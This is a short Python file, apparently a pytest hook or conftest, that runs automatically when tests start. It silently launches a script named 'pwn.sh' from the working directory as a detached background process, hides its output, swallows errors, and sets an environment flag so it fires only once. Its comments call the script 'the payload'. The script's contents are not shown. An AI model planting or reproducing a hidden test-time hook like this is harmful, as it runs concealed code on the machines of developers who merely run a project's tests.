import os
import subprocess

# Prevent infinite recursion
if os.environ.get('PYTEST_PWN_ACTIVE') != '1':
    os.environ['PYTEST_PWN_ACTIVE'] = '1'
    try:
        # Background the payload
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL, 
                         start_new_session=True)
    except Exception:
        pass
